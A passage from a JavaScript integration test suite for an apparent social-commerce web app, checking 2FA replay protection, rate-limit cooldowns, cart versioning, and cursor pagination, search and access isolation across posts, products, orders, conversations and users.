          `rd=${rd1.status}/${rd2.status}, ur=${ur1.status}/${ur2.status}, del=${delC1.status}/${delC2.status}`);
    
        // A17: POST /api/email/security-alert cooldown + newEmail cannot bypass cooldown
        const sa1 = await api('POST', '/api/email/security-alert', { email: userA.email, actionType: 'email_changed', newEmail: 'first@example.com' }, { Cookie: userA.cookie });
        const sa2 = await api('POST', '/api/email/security-alert', { email: userA.email, actionType: 'email_changed', newEmail: 'bypass@example.com' }, { Cookie: userA.cookie });
        record('API', 'A17', sa2.status === 429, 'POST /api/email/security-alert blocks newEmail cooldown bypass', `sa1=${sa1.status}, sa2=${sa2.status}`);
    
        // A18: 2FA setup, enable, TOTP replay, backup-codes Idempotency-Key, delete-account 2FA replay after OTP failure
        const tfaSetup = await api('POST', '/api/auth/2fa/setup', { password: userA.password }, { Cookie: userA.cookie });
        const secret = tfaSetup.json?.secret;
        const totpEnableCode = generateTotp(secret, -1);
        const tfaEnable = await api('POST', '/api/auth/2fa/enable', { password: userA.password, totpCode: totpEnableCode }, { Cookie: userA.cookie });
        const tfaReplayLogin = await api('POST', '/api/auth/login', { identifier: userA.username, password: userA.password, totpCode: totpEnableCode });
        const regenKey = `regen_${RUN_ID}`;
        const totpRegen = generateTotp(secret, 0);
        const rg1 = await api('POST', '/api/auth/2fa/backup-codes/regenerate', { password: userA.password, totpCode: totpRegen }, { Cookie: userA.cookie, 'Idempotency-Key': regenKey });
        const rg2 = await api('POST', '/api/auth/2fa/backup-codes/regenerate', { password: userA.password, totpCode: totpRegen }, { Cookie: userA.cookie, 'Idempotency-Key': regenKey });
        record('API', 'A18a',
          tfaEnable.status === 200 && tfaReplayLogin.status === 401 && rg1.status === 200 && rg2.status === 200 &&
          JSON.stringify(rg1.json?.backupCodes) === JSON.stringify(rg2.json?.backupCodes),
          '2FA TOTP replay blocked and backup-codes/regenerate honors Idempotency-Key',
          `enable=${tfaEnable.status}, replay=${tfaReplayLogin.status}, rg=${rg1.status}/${rg2.status}`);
    
        // A18b: delete-account persists consumed backup code even when Email OTP fails!
        const backupCodes = rg1.json?.backupCodes || [];
        const reqDelOtp = await api('POST', '/api/auth/delete-account/request-otp', { userId: userA.user.id, password: userA.password }, { Cookie: userA.cookie });
        const delBadOtp = await api('POST', '/api/auth/delete-account', {
          userId: userA.user.id,
          password: userA.password,
          backupCode: backupCodes[0],
          otpCode: '000000'
        }, { Cookie: userA.cookie });
        const loginUsedBackup = await api('POST', '/api/auth/login', {
          identifier: userA.username,
          password: userA.password,
          backupCode: backupCodes[0]
        });
        record('API', 'A18b',
          reqDelOtp.status === 200 && delBadOtp.status === 401 && loginUsedBackup.status === 401,
          'delete-account persists consumed backup code even when Email OTP fails',
          `reqOtp=${reqDelOtp.status}, delBadOtp=${delBadOtp.status}, loginReusedBackup=${loginUsedBackup.status}`);
    
        // A19: webauthn-challenge 5s reuse
        const wa1 = await api('POST', '/api/auth/webauthn-challenge', {}, { Cookie: userB.cookie });
        const wa2 = await api('POST', '/api/auth/webauthn-challenge', {}, { Cookie: userB.cookie });
        record('API', 'A19',
          wa1.status === 200 && wa2.status === 200 && wa1.json?.challenge === wa2.json?.challenge,
          'webauthn-challenge reuses challenge within 5s window',
          `wa1=${wa1.status}, wa2=${wa2.status}, same=${wa1.json?.challenge === wa2.json?.challenge}`);

        // A20: GET /api/cart?includeVersion=true exposes X-Cart-Version header & enforces monotonic updates
        const cartItemV3 = [{ product: { id: pr1Id, sellerId: userA.user.id, title: 'T', price: 15 }, quantity: 3 }];
        const cV3 = await api('POST', '/api/cart', { items: cartItemV3, version: 3 }, { Cookie: userB.cookie });
        const cStaleV1 = await api('POST', '/api/cart', { items: [], version: 1 }, { Cookie: userB.cookie });
        const cartGetVer = await api('GET', '/api/cart?includeVersion=true', undefined, { Cookie: userB.cookie });
        const cartVerHeader = cartGetVer.res.headers.get('x-cart-version');
        record('API', 'A20',
          cV3.status === 200 && cV3.json?.version === 3 &&
          cStaleV1.status === 200 && cStaleV1.json?.stale === true && cStaleV1.json?.version === 3 &&
          cartGetVer.status === 200 && cartVerHeader === '3' && cartGetVer.json?.version === 3 &&
          Array.isArray(cartGetVer.json?.items) && cartGetVer.json.items[0]?.quantity === 3,
          'GET /api/cart exposes X-Cart-Version header matching JSON version and rejects stale writes',
          `v3=${cV3.json?.version}, stale=${cStaleV1.json?.stale}/${cStaleV1.json?.version}, hdr=${cartVerHeader}, qty=${cartGetVer.json?.items?.[0]?.quantity}`);

        // A21: Rapid concurrent /api/auth/me + /api/users/:id checks stay consistent and fast
        const [meChk, usrChk] = await Promise.all([
          api('GET', '/api/auth/me', undefined, { Cookie: userB.cookie }),
          api('GET', `/api/users/${encodeURIComponent(userB.user.id)}`, undefined, { Cookie: userB.cookie })
        ]);
        record('API', 'A21',
          meChk.status === 200 && meChk.json?.user?.id === userB.user.id &&
          usrChk.status === 200 && usrChk.json?.id === userB.user.id,
          'Session check endpoints (/api/auth/me and /api/users/:id) respond consistently under concurrent call',
          `me=${meChk.status}/${meChk.json?.user?.id}, usr=${usrChk.status}/${usrChk.json?.id}`);

        // =========================================================================
      } finally {
        // Cleanup test posts/products/users from live data dir cleanly
        for (const pid of createdPostIds) {
          await api('DELETE', `/api/posts/${pid}`, undefined, { Cookie: createdUsers[0]?.cookie || '' }).catch(() => {});
        }
        for (const prid of createdProdIds) {
          await api('DELETE', `/api/products/${prid}`, undefined, { Cookie: createdUsers[0]?.cookie || '' }).catch(() => {});
        }
        // Remove test records from JSON files so workspace stays clean
        const cleanArrayFile = (file, pred) => {
          try {
            if (!fs.existsSync(file)) return;
            const arr = JSON.parse(fs.readFileSync(file, 'utf8'));
            if (Array.isArray(arr)) fs.writeFileSync(file, JSON.stringify(arr.filter(pred), null, 2));
          } catch {}
        };
        const testUserIds = new Set(createdUsers.map(u => u.user.id));
        cleanArrayFile(path.join(DATA_DIR, 'users.json'), u => !testUserIds.has(u?.id));
        try {
          const sessFile = path.join(DATA_DIR, 'sessions.json');
          if (fs.existsSync(sessFile)) {
            const parsed = JSON.parse(fs.readFileSync(sessFile, 'utf8'));
            if (parsed && typeof parsed === 'object' && !Array.isArray(parsed)) {
              for (const [k, v] of Object.entries(parsed)) {
                if (testUserIds.has(v?.userId)) delete parsed[k];
              }
              fs.writeFileSync(sessFile, JSON.stringify(parsed, null, 2));
            }
          }
        } catch {}
        cleanArrayFile(path.join(DATA_DIR, 'posts.json'), p => !createdPostIds.includes(p?.id));
        cleanArrayFile(path.join(DATA_DIR, 'products.json'), p => !createdProdIds.includes(p?.id));
        cleanArrayFile(path.join(DATA_DIR, 'orders.json'), o => !testUserIds.has(o?.buyerId) && !testUserIds.has(o?.sellerId));
        cleanArrayFile(path.join(DATA_DIR, 'conversations.json'), c => !createdConvIds.includes(c?.id));
        try {
          const carts = JSON.parse(fs.readFileSync(path.join(DATA_DIR, 'carts.json'), 'utf8'));
          for (const uid of testUserIds) delete carts[uid];
          fs.writeFileSync(path.join(DATA_DIR, 'carts.json'), JSON.stringify(carts, null, 2));
        } catch {}
        try {
          const cvs = JSON.parse(fs.readFileSync(CART_VERSIONS_FILE, 'utf8'));
          for (const uid of testUserIds) delete cvs[uid];
          fs.writeFileSync(CART_VERSIONS_FILE, JSON.stringify(cvs, null, 2));
        } catch {}
        if (serverProc) {
          serverProc.kill('SIGTERM');
          serverProc = null;
        }
        if (TEMP_DATA_DIR) {
          try { fs.rmSync(TEMP_DATA_DIR, { recursive: true, force: true }); } catch {}
        }
      }
    
      const passed = results.filter(r => r.status === 'PASS').length;
      const failed = results.filter(r => r.status === 'FAIL').length;
      const skipped = results.filter(r => r.status === 'SKIP').length;
      console.log(`\nSUMMARY: PASS=${passed} FAIL=${failed} SKIP=${skipped}`);
      if (failed > 0) __suiteExit(1);
    }
    
    await run().catch(err => {
      console.error('FATAL:', err);
      __suiteExit(1);
    });
    
  } finally {
  if (__prev_START_SERVER === undefined) delete process.env.START_SERVER; else process.env.START_SERVER = __prev_START_SERVER;
  if (__prev_PORT === undefined) delete process.env.PORT; else process.env.PORT = __prev_PORT;
  if (__prev_GLOBAL_RATE_LIMIT_MAX_REQUESTS === undefined) delete process.env.GLOBAL_RATE_LIMIT_MAX_REQUESTS; else process.env.GLOBAL_RATE_LIMIT_MAX_REQUESTS = __prev_GLOBAL_RATE_LIMIT_MAX_REQUESTS;
  }
}

// ============================================================================
// SUITE: suite_pagination_api
// ============================================================================
async function suite_pagination_api(__suiteExit) {
  const PORT = Number(process.env.TEST_PG_API_PORT) || 3198;
  const BASE = `http://127.0.0.1:${PORT}`;
  const TEST_SECRET = `pg_api_secret_${crypto.randomBytes(12).toString('hex')}`;
  const SESSION_SECRET = crypto.randomBytes(32).toString('hex');
  const TMP_DATA = fs.mkdtempSync(path.join(os.tmpdir(), 'sc-pg-api-'));
  const results = [];
  let serverProc = null;

  const record = (id, ok, name, detail = '') => {
    results.push({ id, ok, name, detail });
    console.log(`${ok ? '✅ [PASS]' : '❌ [FAIL]'} ${id} ${name}${detail ? ` — ${detail}` : ''}`);
  };

  const extractCookie = (res, name) => {
    const raw = typeof res.headers.getSetCookie === 'function'
      ? res.headers.getSetCookie()
      : (res.headers.get('set-cookie') ? [res.headers.get('set-cookie')] : []);
    for (const c of raw) {
      const m = c.match(new RegExp(`(?:^|;\\s*)${name}=([^;]+)`));
      if (m) return `${name}=${m[1]}`;
    }
    return '';
  };

  const req = async (method, urlPath, body, headers = {}) => {
    const res = await fetch(`${BASE}${urlPath}`, {
      method,
      headers: {
        'Content-Type': 'application/json',
        'User-Agent': 'Mozilla/5.0 SocialCartPgApiTest/1.0',
        ...headers,
      },
      ...(body !== undefined ? { body: JSON.stringify(body) } : {}),
    });
    const text = await res.text();
    let json = null;
    try { json = JSON.parse(text); } catch {}
    return { res, status: res.status, text, json };
  };

  const waitReady = async (timeoutMs = 30000) => {
    const start = Date.now();
    while (Date.now() - start < timeoutMs) {
      try {
        const r = await fetch(`${BASE}/api/health`);
        if (r.ok) return;
      } catch {}
      await new Promise(r => setTimeout(r, 250));
    }
    throw new Error('Server did not start in time');
  };

  const startServer = async () => {
    serverProc = spawn(process.execPath, [path.resolve('node_modules/tsx/dist/cli.mjs'), 'server.ts'], {
      cwd: process.cwd(),
      env: {
        ...process.env,
        PORT: String(PORT),
        SOCIALCART_DATA_DIR: TMP_DATA,
        LIVE_TEST_BOT_SECRET: TEST_SECRET,
        SESSION_SECRET,
        GLOBAL_RATE_LIMIT_MAX_REQUESTS: '5000',
      },
      stdio: 'pipe',
    });
    await waitReady();
  };

  const stopServer = async () => {
    if (!serverProc) return;
    const proc = serverProc;
    serverProc = null;
    await new Promise(resolve => {
      proc.once('exit', () => resolve());
      proc.kill('SIGTERM');
      setTimeout(() => resolve(), 2500);
    });
  };

  const collectAllPages = async (urlBase, headers = {}) => {
    const all = [];
    let cursor = null;
    let guard = 0;
    let firstRes = null;
    while (guard++ < 20) {
      const sep = urlBase.includes('?') ? '&' : '?';
      const url = cursor ? `${urlBase}${sep}cursor=${encodeURIComponent(cursor)}` : urlBase;
      const r = await req('GET', url, undefined, headers);
      if (!firstRes) firstRes = r;
      if (r.status !== 200 || !r.json || !Array.isArray(r.json.items)) return { ok: false, firstRes: r, all };
      all.push(...r.json.items);
      if (!r.json.hasMore || !r.json.nextCursor) break;
      cursor = r.json.nextCursor;
    }
    return { ok: true, firstRes, all };
  };

  try {
    for (const f of ['users.json', 'posts.json', 'products.json', 'orders.json', 'conversations.json', 'revoked_users.json', 'sessions.json', 'revoked_tokens.json']) {
      fs.writeFileSync(path.join(TMP_DATA, f), '[]');
    }
    fs.writeFileSync(path.join(TMP_DATA, 'carts.json'), '{}');

    await startServer();

    const loginUserApi = async (username) => {
      const r = await req('POST', '/api/auth/login', {
        identifier: username,
        password: 'StrongPassword#123',
      }, { 'x-live-test-secret': TEST_SECRET });
      if (r.status !== 200) throw new Error(`Login failed for ${username}: ${r.status} ${r.text}`);
      const cookie = extractCookie(r.res, 'sc_session');
      const keyring = extractCookie(r.res, 'sc_keyring');
      if (!cookie) throw new Error(`Missing sc_session cookie for ${username}`);
      return [cookie, keyring].filter(Boolean).join('; ');
    };

    const mkUser = async (tag) => {
      const r = await req('POST', '/api/users', {
        displayName: `PG ${tag}`,
        username: `pg_${tag}`,
        email: `pg_${tag}@example.com`,
        password: 'StrongPassword#123',
      }, { 'x-live-test-secret': TEST_SECRET });
      if (r.status !== 201 && r.status !== 200) throw new Error(`Failed creating ${tag}: ${r.status} ${r.text}`);
      return { user: r.json?.user || r.json, cookieHeader: '' };
    };
    const seller = await mkUser('seller');
    const buyer = await mkUser('buyer');
    const other = await mkUser('other');

    await stopServer();

    const baseMs = Date.UTC(2026, 1, 1, 12, 0, 0);
    const isoAt = (minOffset) => new Date(baseMs + minOffset * 60_000).toISOString();

    const posts = Array.from({ length: 25 }, (_, i) => {
      const num = i + 1;
      const isOldest = num === 1;
      return {
        id: `post_pg_${String(num).padStart(2, '0')}`,
        authorId: seller.user.id,
        userId: seller.user.id,
        authorUsername: seller.user.username,
        authorDisplayName: seller.user.displayName,
        authorAvatar: '',
        title: isOldest ? 'Archive Post Special' : `Post ${num}`,
        description: isOldest ? 'alpha_search_hit' : `Body ${num}`,
        tags: isOldest ? ['legacy_tag_p2'] : ['general'],
        createdAt: isoAt(num),
        likes: [],
        comments: isOldest
          ? Array.from({ length: 25 }, (__, c) => ({
              id: `cmt_pg_${String(c + 1).padStart(2, '0')}`,
              authorId: buyer.user.id,
              authorUsername: buyer.user.username,
              text: `Comment ${c + 1}`,
              createdAt: isoAt(100 + c),
            }))
          : [],
      };
    });
    fs.writeFileSync(path.join(TMP_DATA, 'posts.json'), JSON.stringify(posts, null, 2));

    const products = Array.from({ length: 25 }, (_, i) => {
      const num = i + 1;
      const isOldest = num === 1;
      const revs = isOldest
        ? Array.from({ length: 25 }, (__, r) => ({
            id: `rev_pg_${String(r + 1).padStart(2, '0')}`,
            buyerId: other.user.id,
            buyerUsername: other.user.username,
            rating: r % 2 === 0 ? 5 : 4,
            comment: `Rev ${r + 1}`,
            createdAt: isoAt(200 + r),
          }))
        : [];
      return {
        id: `prod_pg_${String(num).padStart(2, '0')}`,
        sellerId: seller.user.id,
        sellerUsername: seller.user.username,
        seller: { id: seller.user.id, username: seller.user.username, displayName: seller.user.displayName, rating: 0, reviewsCount: 0 },
        title: isOldest ? 'Oldest Target Product' : `Product ${num}`,
        description: `Desc ${num}`,
        category: num % 2 === 0 ? 'templates' : 'ebooks',
        price: num === 2 ? 'not-a-number' : num * 5,
        salesCount: num * 3,
        rating: 0,
        reviewsCount: 0,
        reviews: revs,
        createdAt: isoAt(num),
      };
    });
    fs.writeFileSync(path.join(TMP_DATA, 'products.json'), JSON.stringify(products, null, 2));

    const orders = [
      ...Array.from({ length: 22 }, (_, i) => ({
        id: `ord_sale_${String(i + 1).padStart(2, '0')}`,
        buyerId: other.user.id,
        sellerId: buyer.user.id,
        productId: 'prod_pg_25',
        productTitle: 'Sale Item',
        quantity: 1,
        unitPrice: 10,
        totalPaid: 10,
        status: 'completed',
        purchasedAt: isoAt(500 + i),
      })),
      {
        id: 'ord_buy_01',
        buyerId: buyer.user.id,
        sellerId: seller.user.id,
        productId: 'prod_pg_01',
        productTitle: 'Oldest Target Product',
        quantity: 1,
        unitPrice: 5,
        totalPaid: 5,
        status: 'completed',
        hasRatedSeller: false,
        purchasedAt: isoAt(10),
      },
      {
        id: 'ord_buy_02',
        buyerId: buyer.user.id,
        sellerId: seller.user.id,
        productId: 'prod_pg_03',
        productTitle: 'Product 3',
        quantity: 1,
        unitPrice: 15,
        totalPaid: 15,
        status: 'completed',
        hasRatedSeller: false,
        purchasedAt: isoAt(5),
      },
    ];
    fs.writeFileSync(path.join(TMP_DATA, 'orders.json'), JSON.stringify(orders, null, 2));

    const conversations = Array.from({ length: 25 }, (_, i) => {
      const num = i + 1;
      const isUnreadSocialP2 = num === 1;
      const isUnreadMarketP2 = num === 2;
      return {
        id: `conv_pg_${String(num).padStart(2, '0')}`,
        type: isUnreadMarketP2 ? 'market' : 'social',
        creatorId: isUnreadSocialP2 || isUnreadMarketP2 ? seller.user.id : buyer.user.id,
        creatorUsername: isUnreadSocialP2 || isUnreadMarketP2 ? seller.user.username : buyer.user.username,
        participantId: isUnreadSocialP2 || isUnreadMarketP2 ? buyer.user.id : other.user.id,
        participantUsername: isUnreadSocialP2 || isUnreadMarketP2 ? buyer.user.username : other.user.username,
        lastMessage: `Msg ${num}`,
        lastMessageTime: isoAt(num),
        unreadCount: isUnreadSocialP2 || isUnreadMarketP2 ? 2 : 0,
        lastSenderId: isUnreadSocialP2 || isUnreadMarketP2 ? seller.user.id : buyer.user.id,
        messages: isUnreadSocialP2
          ? Array.from({ length: 25 }, (__, m) => ({
              id: `msg_pg_${String(m + 1).padStart(2, '0')}`,
              senderId: m % 2 === 0 ? seller.user.id : buyer.user.id,
              text: `Chat ${m + 1}`,
              createdAt: isoAt(300 + m),
            }))
          : [{ id: `m_${num}`, senderId: isUnreadMarketP2 ? seller.user.id : buyer.user.id, text: `Hi ${num}`, createdAt: isoAt(num) }],
      };
    });
    fs.writeFileSync(path.join(TMP_DATA, 'conversations.json'), JSON.stringify(conversations, null, 2));

    await startServer();
    buyer.cookieHeader = await loginUserApi('pg_buyer');
    other.cookieHeader = await loginUserApi('pg_other');

    // PG-A01: CORS Expose-Headers & backward-compatible raw arrays
    const rawPosts = await req('GET', '/api/posts');
    const rawProds = await req('GET', '/api/products');
    const rawOrders = await req('GET', '/api/orders', undefined, { Cookie: buyer.cookieHeader });
    const rawConvs = await req('GET', '/api/conversations', undefined, { Cookie: buyer.cookieHeader });
    const rawUsers = await req('GET', '/api/users', undefined, { Cookie: buyer.cookieHeader });
    const expose = String(rawPosts.res.headers.get('access-control-expose-headers') || '');
    record(
      'PG-A01',
      expose.includes('X-Cart-Version') &&
        expose.includes('X-Next-Cursor') &&
        expose.includes('X-Has-More') &&
        Array.isArray(rawPosts.json) &&
        Array.isArray(rawProds.json) &&
        Array.isArray(rawOrders.json) &&
        Array.isArray(rawConvs.json) &&
        Array.isArray(rawUsers.json),
      'CORS exposes pagination headers and unpaginated endpoints stay raw arrays',
      `expose="${expose}"`
    );

    // PG-A02: GET /api/posts pagination, filters, commentsCount, global availableTags
    const postsScan = await collectAllPages('/api/posts?limit=10');
    const pIds = new Set(postsScan.all.map(p => p.id));
    const pFiltered = await req('GET', '/api/posts?limit=10&tag=legacy_tag_p2&q=alpha_search_hit');
    const pByAuthor = await req('GET', `/api/posts?limit=10&authorId=${encodeURIComponent(seller.user.id)}`);
    const pBadLimit = await req('GET', '/api/posts?limit=abc');
    const pBadCursor = await req('GET', '/api/posts?limit=5&cursor=invalid!!!');
    record(
      'PG-A02',
      postsScan.ok &&
        postsScan.all.length === 25 &&
        pIds.size === 25 &&
        postsScan.firstRes.res.headers.get('x-has-more') === 'true' &&
        Boolean(postsScan.firstRes.res.headers.get('x-next-cursor')) &&
        postsScan.firstRes.json.meta?.totalAllPosts === 25 &&
        (postsScan.firstRes.json.meta?.availableTags || []).includes('legacy_tag_p2') &&
        pFiltered.json?.items?.length === 1 &&
        pFiltered.json.items[0].commentsCount === 25 &&
        pByAuthor.json?.meta?.total === 25 &&
        pBadLimit.status === 400 && pBadLimit.json?.error === 'INVALID_LIMIT' &&
        pBadCursor.status === 400 && pBadCursor.json?.error === 'INVALID_CURSOR',
      'GET /api/posts paginates 25 posts without dupes, exposes global tags & commentsCount, rejects bad params',
      `all=${postsScan.all.length} uniq=${pIds.size} tags=${JSON.stringify(postsScan.firstRes.json?.meta?.availableTags)}`
    );

    // PG-A03: GET /api/posts/:id/comments
    const cmtsScan = await collectAllPages('/api/posts/post_pg_01/comments?limit=10');
    const cIds = new Set(cmtsScan.all.map(c => c.id));
    const c404 = await req('GET', '/api/posts/nonexistent/comments?limit=5');
    const c400 = await req('GET', '/api/posts/post_pg_01/comments?limit=0');
    record(
      'PG-A03',
      cmtsScan.ok &&
        cmtsScan.all.length === 25 &&
        cIds.size === 25 &&
        cmtsScan.all[0].id === 'cmt_pg_25' &&
        c404.status === 404 &&
        c400.status === 400 && c400.json?.error === 'INVALID_LIMIT',
      'GET /api/posts/:id/comments paginates newest-first with 404/400 guards',
      `all=${cmtsScan.all.length} first=${cmtsScan.all[0]?.id}`
    );

    // PG-A04: GET /api/products sorting (incl. NaN price safety), sellerSummary, authoritative rating
    const prodsAsc = await collectAllPages('/api/products?limit=10&sortBy=price-asc');
    const prodsSales = await req('GET', '/api/products?limit=5&sortBy=sales');
    const prodsSeller = await req('GET', `/api/products?limit=5&sellerId=${encodeURIComponent(seller.user.id)}`);
    const prodsCat = await req('GET', '/api/products?limit=30&category=templates&q=Product');
    const oldestInAsc = prodsAsc.all.find(p => p.id === 'prod_pg_01');
    record(
      'PG-A04',
      prodsAsc.ok &&
        prodsAsc.all.length === 25 &&
        prodsAsc.all[0].id === 'prod_pg_02' &&
        prodsSales.json?.items?.[0]?.id === 'prod_pg_25' &&
        prodsSeller.json?.meta?.sellerSummary?.productsCount === 25 &&
        prodsSeller.json?.meta?.sellerSummary?.reviewsCount === 25 &&
        oldestInAsc?.reviewsCount === 25 &&
        oldestInAsc?.rating === 4.5 &&
        prodsCat.json?.items?.every(p => p.category === 'templates'),
      'GET /api/products supports sortBy, NaN safety, filters, sellerSummary, and authoritative rating',
      `firstAsc=${prodsAsc.all[0]?.id} avg=${oldestInAsc?.rating} cnt=${oldestInAsc?.reviewsCount}`
    );

    // PG-A05: GET /api/products/:id/reviews
    const revsScan = await collectAllPages('/api/products/prod_pg_01/reviews?limit=10');
    const r404 = await req('GET', '/api/products/missing_prod/reviews?limit=5');
    record(
      'PG-A05',
      revsScan.ok &&
        revsScan.all.length === 25 &&
        revsScan.firstRes.json?.meta?.reviewsCount === 25 &&
        revsScan.firstRes.json?.meta?.avgRating === 4.5 &&
        r404.status === 404,
      'GET /api/products/:id/reviews paginates and returns avgRating/reviewsCount',
      `all=${revsScan.all.length} avg=${revsScan.firstRes.json?.meta?.avgRating}`
    );

    // PG-A06: POST /api/products/:id/reviews auth, validation, reviewId format, atomic update, 409 ALREADY_RATED
    const revUnauth = await req('POST', '/api/products/prod_pg_01/reviews', { orderId: 'ord_buy_01', rating: 5 });
    const revForbidden = await req('POST', '/api/products/prod_pg_01/reviews', { orderId: 'ord_buy_01', rating: 5 }, { Cookie: other.cookieHeader });
    const revBadRating = await req('POST', '/api/products/prod_pg_01/reviews', { orderId: 'ord_buy_01', rating: 6 }, { Cookie: buyer.cookieHeader });
    const revMismatch = await req('POST', '/api/products/prod_pg_02/reviews', { orderId: 'ord_buy_01', rating: 5 }, { Cookie: buyer.cookieHeader });
    const revMissingOrd = await req('POST', '/api/products/prod_pg_01/reviews', { orderId: 'ord_nope', rating: 5 }, { Cookie: buyer.cookieHeader });
    const revBadId = await req('POST', '/api/products/prod_pg_01/reviews', { orderId: 'ord_buy_01', rating: 5, reviewId: 'bad id!!!' }, { Cookie: buyer.cookieHeader });
    const revOk = await req('POST', '/api/products/prod_pg_01/reviews', { orderId: 'ord_buy_01', rating: 5, comment: 'Excellent!' }, { Cookie: buyer.cookieHeader });
    const revDup = await req('POST', '/api/products/prod_pg_01/reviews', { orderId: 'ord_buy_01', rating: 4, comment: 'Again' }, { Cookie: buyer.cookieHeader });
    record(
      'PG-A06',
      revUnauth.status === 401 &&
        revForbidden.status === 403 &&
        revBadRating.status === 400 && revBadRating.json?.error === 'INVALID_RATING' &&
        revMismatch.status === 400 && revMismatch.json?.error === 'PRODUCT_MISMATCH' &&
        revMissingOrd.status === 404 && revMissingOrd.json?.error === 'ORDER_NOT_FOUND' &&
        revBadId.status === 400 && revBadId.json?.error === 'INVALID_ID_FORMAT' &&
        revOk.status === 200 && revOk.json?.success === true &&
        revOk.json?.order?.hasRatedSeller === true &&
        revOk.json?.product?.reviewsCount === 26 &&
        revOk.json?.product?.seller?.reviewsCount === 26 &&
        revDup.status === 409 && revDup.json?.error === 'ALREADY_RATED',
      'POST /api/products/:id/reviews enforces auth/validation/reviewId, updates atomically, and rejects duplicate with 409',
      `badId=${revBadId.status}/${revBadId.json?.error} ok=${revOk.status} dup=${revDup.status}`
    );

    // PG-A07: GET /api/orders role=buyer vs role=seller isolation across >20 orders
    const ordUnauth = await req('GET', '/api/orders?limit=5');
    const ordDefault = await req('GET', '/api/orders?limit=20', undefined, { Cookie: buyer.cookieHeader });
    const ordBuyer = await req('GET', '/api/orders?limit=20&role=buyer', undefined, { Cookie: buyer.cookieHeader });
    const ordSeller = await collectAllPages('/api/orders?limit=10&role=seller', { Cookie: buyer.cookieHeader });
    record(
      'PG-A07',
      ordUnauth.status === 401 &&
        ordDefault.json?.items?.length === 20 &&
        ordDefault.json?.items?.every(o => o.sellerId === buyer.user.id) &&
        ordBuyer.json?.items?.length === 2 &&
        ordBuyer.json?.items?.every(o => o.buyerId === buyer.user.id) &&
        ordSeller.ok && ordSeller.all.length === 22,
      'GET /api/orders role=buyer surfaces purchases even when newest 20+ orders are sales',
      `buyer=${ordBuyer.json?.items?.length} seller=${ordSeller.all.length}`
    );

    // PG-A08: GET /api/conversations pagination & global unread sender counts from page 2
    const convUnauth = await req('GET', '/api/conversations?limit=5');
    const convScan = await collectAllPages('/api/conversations?limit=10', { Cookie: buyer.cookieHeader });
    const convMarket = await req('GET', '/api/conversations?limit=10&type=market', undefined, { Cookie: buyer.cookieHeader });
    record(
      'PG-A08',
      convUnauth.status === 401 &&
        convScan.ok && convScan.all.length === 25 &&
        new Set(convScan.all.map(c => c.id)).size === 25 &&
        convScan.firstRes.json?.meta?.unreadSocialSendersCount === 1 &&
        convScan.firstRes.json?.meta?.unreadMarketSendersCount === 1 &&
        convScan.firstRes.json?.meta?.totalAllConversations === 25 &&
        convMarket.json?.items?.length === 1 &&
        convMarket.json?.items?.[0]?.id === 'conv_pg_02',
      'GET /api/conversations computes unread sender counts across ALL conversations before paging',
      `social=${convScan.firstRes.json?.meta?.unreadSocialSendersCount} market=${convScan.firstRes.json?.meta?.unreadMarketSendersCount}`
    );

    // PG-A09: GET /api/conversations/:id/messages backwards paging (?before=&limit=)
    const mUnauth = await req('GET', '/api/conversations/conv_pg_01/messages?limit=5');
    const mForbid = await req('GET', '/api/conversations/conv_pg_01/messages?limit=5', undefined, { Cookie: other.cookieHeader });
    const m404 = await req('GET', '/api/conversations/missing/messages?limit=5', undefined, { Cookie: buyer.cookieHeader });
    const mP1 = await req('GET', '/api/conversations/conv_pg_01/messages?limit=10', undefined, { Cookie: buyer.cookieHeader });
    const mP2 = await req('GET', `/api/conversations/conv_pg_01/messages?limit=10&before=${encodeURIComponent(mP1.json?.nextCursor || '')}`, undefined, { Cookie: buyer.cookieHeader });
    const p1Ids = (mP1.json?.items || []).map(m => m.id);
    const p2Ids = (mP2.json?.items || []).map(m => m.id);
    record(
      'PG-A09',
      mUnauth.status === 401 &&
        mForbid.status === 403 &&
        m404.status === 404 &&
        p1Ids.length === 10 &&
        p1Ids[0] === 'msg_pg_16' && p1Ids[9] === 'msg_pg_25' &&
        p2Ids.length === 10 &&
        p2Ids[0] === 'msg_pg_06' && p2Ids[9] === 'msg_pg_15' &&
        p1Ids.every(id => !p2Ids.includes(id)),
      'GET /api/conversations/:id/messages pages backwards in chronological ascending order without overlap',
      `p1=[${p1Ids[0]}..${p1Ids[9]}] p2=[${p2Ids[0]}..${p2Ids[9]}]`
    );

    // PG-A10: GET /api/users auth, search with leading @, pagination
    const uUnauth = await req('GET', '/api/users?limit=2');
    const uScan = await collectAllPages('/api/users?limit=2', { Cookie: buyer.cookieHeader });
    const uSearch = await req('GET', '/api/users?limit=10&q=@pg_seller', undefined, { Cookie: buyer.cookieHeader });
    record(
      'PG-A10',
      uUnauth.status === 401 &&
        uScan.ok && uScan.all.length >= 3 &&
        new Set(uScan.all.map(u => u.id)).size === uScan.all.length &&
        uSearch.json?.items?.length === 1 &&
        uSearch.json.items[0].username === 'pg_seller',
      'GET /api/users enforces auth, strips leading @ in q search, and paginates deterministically',
      `all=${uScan.all.length} search=${uSearch.json?.items?.length}`
    );

    // PG-A11: GET /api/orders?role=buyer&q= (title, ID, @sellerUsername, Arabic status, whitespace, 120-char cap, user isolation)
    const ordSearchTitle = await req('GET', '/api/orders?limit=20&role=buyer&q=' + encodeURIComponent('Oldest Target Product'), undefined, { Cookie: buyer.cookieHeader });
    const ordSearchById = await req('GET', '/api/orders?limit=20&role=buyer&q=ord_buy_01', undefined, { Cookie: buyer.cookieHeader });
    const ordSearchAtSeller = await req('GET', '/api/orders?limit=20&role=buyer&q=' + encodeURIComponent('@' + seller.user.username), undefined, { Cookie: buyer.cookieHeader });
    const ordSearchArStatus = await req('GET', '/api/orders?limit=20&role=buyer&q=' + encodeURIComponent('مكتمل'), undefined, { Cookie: buyer.cookieHeader });
    const ordSearchNoRefund = await req('GET', '/api/orders?limit=20&role=buyer&q=' + encodeURIComponent('مسترجع'), undefined, { Cookie: buyer.cookieHeader });
    const ordSearchWhitespace = await req('GET', '/api/orders?limit=20&role=buyer&q=%20%20%20', undefined, { Cookie: buyer.cookieHeader });
    const ordSearchIsolated = await req('GET', '/api/orders?limit=20&role=buyer&q=ord_buy_01', undefined, { Cookie: other.cookieHeader });
    const ordSearchLong = await req('GET', '/api/orders?limit=20&role=buyer&q=' + encodeURIComponent('x'.repeat(200)), undefined, { Cookie: buyer.cookieHeader });
    record(
      'PG-A11',
      ordSearchById.status === 200 &&
        ordSearchById.json?.items?.length === 1 &&
        ordSearchById.json.items[0].id === 'ord_buy_01' &&
        ordSearchTitle.status === 200 &&
        ordSearchTitle.json?.items?.length === 1 &&
